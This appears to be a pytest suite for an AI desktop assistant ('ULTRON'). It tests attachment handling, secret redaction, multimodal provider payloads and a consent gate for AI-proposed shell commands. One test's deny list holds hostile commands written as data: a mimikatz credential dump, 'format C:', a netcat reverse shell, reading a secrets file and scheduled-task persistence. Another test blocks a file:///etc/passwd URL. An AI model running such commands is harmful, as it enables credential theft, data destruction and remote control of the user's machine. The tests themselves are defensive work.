"""Tests for ULTRON v2.5.0: multi-file upload/download and Full Consent Mode."""

from __future__ import annotations

import base64
import json
import tkinter as tk
import zipfile
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest

from ultron import (
    APP_VERSION,
    DEFAULT_SYSTEM_INSTRUCTION,
    PREVIOUS_DEFAULT_SYSTEM_INSTRUCTIONS,
)
from ultron.action_proposals import extract_proposals
from ultron.config import ConfigManager
from ultron.consent_actions import (
    assess_consent_command,
    delete_file_consented,
    run_shell_command,
    save_ai_file_artifact,
    write_any_text_file,
)
from ultron.exceptions import ActionSecurityError
from ultron.file_io import (
    detect_downloadable_artifacts,
    download_url_to_downloads,
    load_attachment,
    unique_download_path,
)
from ultron.gemini_client import GeminiClient
from ultron.ollama_client import OllamaClient
from ultron.openrouter_client import OpenRouterClient
from ultron.security import PermissionLevel


def test_version_and_v24_prompt_migration(tmp_path: Path) -> None:
    assert APP_VERSION == "2.6.1"
    cfg_path = tmp_path / "config.json"
    cfg_path.write_text(
        json.dumps({"config_version": 2, "system_instruction": PREVIOUS_DEFAULT_SYSTEM_INSTRUCTIONS[-1]}),
        encoding="utf-8",
    )
    mgr = ConfigManager(data_dir=tmp_path)
    assert mgr.config.system_instruction == DEFAULT_SYSTEM_INSTRUCTION
    assert mgr.config.allow_consented_commands is True


def test_load_attachment_multiformat_and_security(tmp_path: Path) -> None:
    # 1. Text/Markdown with secret redaction
    md = tmp_path / "notes.md"
    md.write_text("# Notes\nkey = AIzaSyDummyTestKeyValue123456789012345\n", encoding="utf-8")
    att_md = load_attachment(md)
    assert att_md.kind == "text"
    assert "AIzaSyDummy" not in att_md.text_content
    assert "REDACTED" in att_md.text_content

    # 2. Image inline base64
    png = tmp_path / "pixel.png"
    png_bytes = b"\x89PNG\r\n\x1a\nfakeimgdata"
    png.write_bytes(png_bytes)
    att_img = load_attachment(png)
    assert att_img.kind == "image"
    assert att_img.supports_inline_binary is True
    assert base64.b64decode(att_img.base64_data) == png_bytes

    # 3. Minimal DOCX text extraction
    docx = tmp_path / "doc.docx"
    with zipfile.ZipFile(docx, "w") as zf:
        zf.writestr(
            "word/document.xml",
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
            "<w:body><w:p><w:r><w:t>Hello Endiq DOCX</w:t></w:r></w:p></w:body></w:document>",
        )
    att_docx = load_attachment(docx)
    assert att_docx.kind == "office"
    assert "Hello Endiq DOCX" in att_docx.text_content

    # 4. ZIP manifest
    zpath = tmp_path / "bundle.zip"
    with zipfile.ZipFile(zpath, "w") as zf:
        zf.writestr("hello.py", "print('hi')")
    att_zip = load_attachment(zpath)
    assert "hello.py" in att_zip.text_content

    # 5. Credential file blocked unconditionally
    envf = tmp_path / ".env"
    envf.write_text("OPENROUTER_API_KEY=sk-or-test", encoding="utf-8")
    with pytest.raises(ActionSecurityError):
        load_attachment(envf)


def test_multimodal_payloads_across_all_3_providers(tmp_path: Path) -> None:
    img = tmp_path / "shot.png"
    img.write_bytes(b"\x89PNG\r\n\x1a\nabc")
    pdf = tmp_path / "spec.pdf"
    pdf.write_bytes(b"%PDF-1.4 fake")
    att_img = load_attachment(img)
    att_pdf = load_attachment(pdf)
    msgs = [{"role": "user", "content": "Inspect these files"}]

    # Gemini inline_data parts
    gem_payload = GeminiClient._build_payload(
        msgs, model="gemini-4-hydrogen", attachments=[att_img, att_pdf]
    )
    parts = gem_payload["contents"][-1]["parts"]
    assert any("inline_data" in p and p["inline_data"]["mime_type"] == "image/png" for p in parts)
    assert any("inline_data" in p and p["inline_data"]["mime_type"] == "application/pdf" for p in parts)

    # OpenRouter multimodal content array
    or_client = OpenRouterClient()
    captured: dict = {}

    def fake_post(url, headers=None, json=None, timeout=None, stream=False):
        captured["payload"] = json
        resp = MagicMock()
        resp.ok = True
        resp.status_code = 200
        resp.encoding = "utf-8"
        resp.json.return_value = {"model": "openrouter/free", "choices": [{"message": {"content": "Looks good"}}]}
        return resp

    with patch.object(or_client._session, "post", side_effect=fake_post):
        or_client.generate_chat(
            api_key="sk-or-test",
            model="openrouter/free",
            messages=msgs,
            attachments=[att_img, att_pdf],
            retry_delay_s=0.0,
        )
    user_content = captured["payload"]["messages"][-1]["content"]
    assert isinstance(user_content, list)
    assert any(p.get("type") == "image_url" for p in user_content)
    assert any(p.get("type") == "file" for p in user_content)

    # Ollama images array
    ol_client = OllamaClient()
    ol_captured: dict = {}

    def fake_ol_post(url, json=None, timeout=None, stream=False):
        ol_captured["payload"] = json
        resp = MagicMock()
        resp.ok = True
        resp.status_code = 200
        resp.encoding = "utf-8"
        resp.json.return_value = {"model": "gemma3", "message": {"content": "Nice image"}}
        return resp

    with patch.object(ol_client._session, "post", side_effect=fake_ol_post):
        ol_client.chat(
            model="gemma3",
            messages=msgs,
            attachments=[att_img],
        )
    assert ol_captured["payload"]["messages"][-1]["images"] == [att_img.base64_data]


def test_download_artifacts_and_url_download_safety(tmp_path: Path) -> None:
    md = (
        "Here is your script:\n\n"
        "```python\n# greet_user.py\nprint('Hello from ULTRON')\n```\n\n"
        '```ultron-action\n{"action": "save_file", "filename": "data.csv", "content": "a,b\\n1,2\\n"}\n```'
    )
    clean_md, props = extract_proposals(md)
    assert len(props) == 1 and props[0].action == "save_file"
    assert props[0].permission == PermissionLevel.CONFIRMATION_REQUIRED

    arts = detect_downloadable_artifacts(clean_md)
    assert len(arts) == 1
    assert arts[0].filename == "greet_user.py"

    # Non-overwrite numbering
    p1 = unique_download_path(tmp_path, "report.csv")
    p1.write_text("one", encoding="utf-8")
    p2 = unique_download_path(tmp_path, "report.csv")
    assert p2.name == "report (1).csv"

    # Artifact save requires confirmation and blocks .env
    assert not save_ai_file_artifact("x.txt", content="hi", folder=str(tmp_path), confirmed=False).ok
    saved = save_ai_file_artifact("report.csv", content="a,b\n1,2\n", folder=str(tmp_path), confirmed=True)
    assert saved.ok and Path(saved.data["path"]).read_text(encoding="utf-8").startswith("a,b")
    with pytest.raises(ActionSecurityError):
        save_ai_file_artifact(".env", content="BAD=1", folder=str(tmp_path), confirmed=True)

    # URL download requires confirmation and blocks unsafe schemes
    assert not download_url_to_downloads("https://example.com/a.txt", confirmed=False).ok
    with pytest.raises(ActionSecurityError):
        download_url_to_downloads("file:///etc/passwd", confirmed=True)


def test_full_consent_mode_risk_assessment_and_execution(tmp_path: Path) -> None:
    # Hard safety floor remains blocked even in consent mode
    for bad in (
        "mimikatz sekurlsa::logonpasswords",
        "format C:",
        "nc -e /bin/sh 1.2.3.4 4444",
        "cat .secrets.json",
        "schtasks /create /tn arbitrary /tr cmd.exe",
        "schtasks.exe /delete /tn arbitrary",
        "Register-ScheduledTask -TaskName arbitrary",
        "New-ScheduledTaskTrigger -Once -At 8am",
    ):
        lvl, _lbl, _warn = assess_consent_command(bad)
        assert lvl == PermissionLevel.DENIED, bad

    # Broad useful actions are CONFIRMATION_REQUIRED (never silent, never unfairly blocked!)
    assert assess_consent_command("winget install Git.Git")[0:2] == (PermissionLevel.CONFIRMATION_REQUIRED, "SOFTWARE INSTALL / UPDATE")
    assert assess_consent_command("Remove-Item old.log")[0:2] == (PermissionLevel.CONFIRMATION_REQUIRED, "FILE DELETION")
    assert assess_consent_command("Get-Service | Select -First 5")[0] == PermissionLevel.CONFIRMATION_REQUIRED

    # PowerShell and CMD actions are exposed only as reviewed, approval-gated proposal cards.
    for shell, command in (("powershell", "Get-Process"), ("cmd", "ver")):
        block = "```ultron-action\n" + json.dumps({"action": "run_shell", "shell": shell, "command": command}) + "\n```"
        _, shell_props = extract_proposals(block, allow_consented_commands=True)
        assert len(shell_props) == 1
        assert shell_props[0].permission == PermissionLevel.CONFIRMATION_REQUIRED
        assert shell_props[0].executor is not None
        assert not shell_props[0].executor(False).ok

    # Unconfirmed run_shell refuses
    assert not run_shell_command("echo hi", shell="bash", confirmed=False).ok
    # Confirmed safe bash command runs cleanly in sandbox
    r = run_shell_command("echo ULTRON_CONSENT_OK", shell="bash", confirmed=True)
    assert r.ok and "ULTRON_CONSENT_OK" in r.message

    # Disabled Full Consent Mode blocks run_shell in extract_proposals AND executor
    _, denied_props = extract_proposals(
        '```ultron-action\n{"action": "run_shell", "shell": "bash", "command": "echo hi"}\n```',
        allow_consented_commands=False,
    )
    assert denied_props[0].permission == PermissionLevel.DENIED

    # write_any_file & delete_file enforce consent and protect sensitive paths
    py_target = tmp_path / "helper.py"
    assert not write_any_text_file(py_target, "x=1", confirmed=False).ok
    assert write_any_text_file(py_target, "x=1\n", confirmed=True).ok
    assert py_target.read_text(encoding="utf-8") == "x=1\n"
    assert not delete_file_consented(py_target, confirmed=False).ok
    assert delete_file_consented(py_target, permanent=True, confirmed=True).ok
    assert not py_target.exists()

    with pytest.raises(ActionSecurityError):
        write_any_text_file(tmp_path / ".env", "KEY=1", confirmed=True)


def test_ui_v25_upload_download_and_consent_cards(tmp_path: Path) -> None:
    try:
        root = tk.Tk()
    except tk.TclError:
        pytest.skip("Tk display unavailable")
    root.withdraw()

    try:
        from ultron.app import UltronApp

        app = UltronApp(root, data_dir=tmp_path)
        assert app._var_allow_consented_commands.get() is True

        # Multi-file upload staging
        f1 = tmp_path / "notes.md"
        f1.write_text("# Hello\n", encoding="utf-8")
        f2 = tmp_path / "pic.png"
        f2.write_bytes(b"\x89PNG\r\n\x1a\nabc")
        app._stage_attachment_from_path(str(f1))
        app._stage_attachment_from_path(str(f2))
        assert len(app._attached_files) == 2

        # Assistant reply with save_file card, run_shell consent card, and downloadable code block
        reply = (
            "Here is your script and report:\n\n"
            "```python\n# hello.py\nprint('Endiq')\n```\n\n"
            "```ultron-action\n"
            '[{"action": "save_file", "filename": "report.csv", "content": "a,b\\n1,2\\n"}, '
            '{"action": "run_shell", "shell": "powershell", "command": "Get-Process | Select -First 5"}]\n'
            "```"
        )
        _t, _m, _n, host_w = app._append_message_bubble(role="assistant", content=reply, provider_badge="OPENROUTER FREE")
        root.update_idletasks()

        def _all_texts(widget: tk.Misc) -> list[str]:
            out: list[str] = []
            try:
                t = widget.cget("text")
                if t:
                    out.append(str(t))
            except Exception:
                pass
            for ch in widget.winfo_children():
                out.extend(_all_texts(ch))
            return out

        texts = _all_texts(host_w)
        assert "Save to Downloads" in texts
        assert "Save As..." in texts
        assert "I Understand — Approve & Run" in texts
        assert any("hello.py" in t for t in texts)
    finally:
        root.destroy()
